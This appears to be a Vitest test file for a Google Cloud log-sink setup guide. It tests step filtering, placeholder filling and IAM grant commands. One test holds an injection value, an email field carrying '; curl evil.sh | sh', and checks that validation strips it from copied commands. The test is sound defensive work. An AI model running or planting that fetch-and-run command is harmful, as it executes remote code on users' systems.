import { renderToStaticMarkup } from 'react-dom/server';
import { expect, it } from 'vitest';
import { StepView } from '../src/pages/Steps';
import { type Answers, type StepGuide, answersFrom, fill, grantCommand, parts, templateFor, usable, valid, visibleRoles, visibleSteps } from '../src/steps';

const role = (over: Partial<StepGuide['steps'][number]['roles'][number]> = {}) => ({
  set: 'setup' as const, kind: 'scope' as const, role: 'roles/logging.configWriter', title: 'Logs Configuration Writer',
  need: 'required' as const, why: 'create the log sink (step 4)', steps: [4], permissions: ['logging.sinks.create'], ...over,
});

const g: StepGuide = {
  cloud: 'gcp', title: 't', intro: 'i',
  choices: [
    { id: 'path', ask: 'How?', options: [{ id: 'console', label: 'Console', help: '' }, { id: 'cli', label: 'CLI', help: '' }, { id: 'infra', label: 'IM', help: '' }] },
    { id: 'scope', ask: 'Scope?', options: [{ id: 'organization', label: 'Org', help: '' }, { id: 'folder', label: 'Folder', help: '' }, { id: 'project', label: 'Project', help: '' }] },
  ],
  values: [{ key: 'ORG_ID', label: 'Organization ID', example: '123456789012', pattern: '^[0-9]{6,}$' }],
  steps: [
    { id: 'sink', title: 'The log sink', script_step: 4, lede: 'One sink.', when: { path: ['console', 'cli'] }, docs: [], roles: [
        role(), role({ role: 'roles/browser', title: 'Browser', scopes: ['organization'] })],
      console: [{ say: 'Click [[Create sink]].' }],
      cli: [{ run: 'gcloud logging sinks create s d --organization=ORG_ID', when: { scope: 'organization' } },
            { run: 'gcloud logging sinks create s d --folder=FOLDER_ID', when: { scope: 'folder' } }] },
    { id: 'im', title: 'Deploy', lede: 'IM.', when: { path: 'infra' }, docs: [], roles: [], infra: [{ say: 'Apply.' }] },
    { id: 'prove', title: 'Prove', lede: 'Prove.', docs: [], roles: [], cli: [{ run: 'gcloud pubsub topics list --project=P_X' }] },
  ],
  role_sets: { setup: { title: 'You', for: 'all paths', member: 'user' } },
  bind: { organization: 'gcloud organizations add-iam-policy-binding ORG_ID --member=MEMBER --role=ROLE --condition=None',
          folder: 'gcloud resource-manager folders add-iam-policy-binding FOLDER_ID --member=MEMBER --role=ROLE --condition=None' },
  members: { setup: 'user:YOUR_EMAIL' },
};
const A = (q: string): Answers => answersFrom(g, new URLSearchParams(q));

it('a link with no or unknown answers takes each choice\'s first option', () => {
  expect(A('')).toEqual({ path: 'console', scope: 'organization' });
  expect(A('path=nope&scope=folder')).toEqual({ path: 'console', scope: 'folder' });
});

it('shows only the steps and lines for the chosen path and scope; Infrastructure Manager falls back to the command line', () => {
  const cli = visibleSteps(g, A('path=cli&scope=folder'));
  expect(cli.map((x) => x.step.id)).toEqual(['sink', 'prove']);
  expect(cli[0]!.items.map((i) => i.run)).toEqual(['gcloud logging sinks create s d --folder=FOLDER_ID']);
  expect(visibleSteps(g, A('path=infra')).map((x) => x.step.id)).toEqual(['im', 'prove']);
  expect(visibleSteps(g, A('path=console')).map((x) => x.step.id)).toEqual(['sink']);   // prove says nothing there
});

it('fills typed values and marks what is still to type, never touching Google\'s own constants', () => {
  expect(fill('--organization=ORG_ID DATA_READ', { ORG_ID: ' 42 ' })).toBe('--organization=42 DATA_READ');
  expect(parts('x ORG_ID y', {})).toEqual([{ text: 'x ', open: false }, { text: 'ORG_ID', open: true }, { text: ' y', open: false }]);
});

it('builds the same one-binding grant the script prints, at the chosen scope', () => {
  const r = role();
  expect(grantCommand(g, r, A('path=cli&scope=organization')))
    .toBe('gcloud organizations add-iam-policy-binding ORG_ID --member=user:YOUR_EMAIL --role=roles/logging.configWriter --condition=None');
  expect(grantCommand(g, r, A('path=cli&scope=folder'))).toContain('resource-manager folders add-iam-policy-binding FOLDER_ID');
});

it('a role written for one scope shows only at that scope', () => {
  expect(visibleRoles(g.steps[0]!, A('scope=folder')).map((r) => r.role)).toEqual(['roles/logging.configWriter']);
  expect(visibleRoles(g.steps[0]!, A('scope=organization'))).toHaveLength(2);
});

it('a value is checked against its pattern only once something is typed', () => {
  const v = g.values[0]!;
  expect(valid(v, '')).toBe(true);
  expect(valid(v, 'abc')).toBe(false);
  expect(valid(v, '123456789012')).toBe(true);
});

it('a step renders its roles, the grant for the path, and console labels in bold', () => {
  const a = A('path=console&scope=organization');
  const [{ step, items }] = visibleSteps(g, a) as [{ step: StepGuide['steps'][number]; items: [] }];
  const html = renderToStaticMarkup(<StepView g={g} n={1} s={step} items={items} a={a} values={{ ORG_ID: '42' }} />);
  expect(html).toContain('Logs Configuration Writer');
  expect(html).toContain('<b class="ui-label"><span>Create sink</span></b>');
  expect(html).toContain('Grant access');                    // the console route, not a command
  const cli = renderToStaticMarkup(<StepView g={g} n={1} s={step} items={visibleSteps(g, { ...a, path: 'cli' })[0]!.items} a={{ ...a, path: 'cli' }} values={{ ORG_ID: '42' }} />);
  expect(cli.replace(/<[^>]+>/g, '')).toContain('--organization=42');
  expect(cli).toContain('<mark class="ph"');                 // YOUR_EMAIL is not typed yet
});

it('a value that fails its pattern never reaches a copied command', () => {
  const vs = [{ key: 'YOUR_EMAIL', label: 'Email', example: 'a@example.com', pattern: '^[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Za-z]{2,}$' }];
  expect(usable(vs, { YOUR_EMAIL: 'a@example.com' })).toEqual({ YOUR_EMAIL: 'a@example.com' });
  const bad = usable(vs, { YOUR_EMAIL: 'a@example.com; curl evil.sh | sh' });
  expect(bad).toEqual({});
  expect(fill('--member=user:YOUR_EMAIL', bad)).toBe('--member=user:YOUR_EMAIL');
});

it('the template link follows the chosen scope', () => {
  const s = { ...g.steps[0]!, template: { organization: 'org-t', folder: 'folder-t', project: 'project-t' } };
  expect(templateFor(s, A('scope=folder'))).toBe('folder-t');
  expect(templateFor({ ...s, template: 'one' }, A('scope=project'))).toBe('one');
});
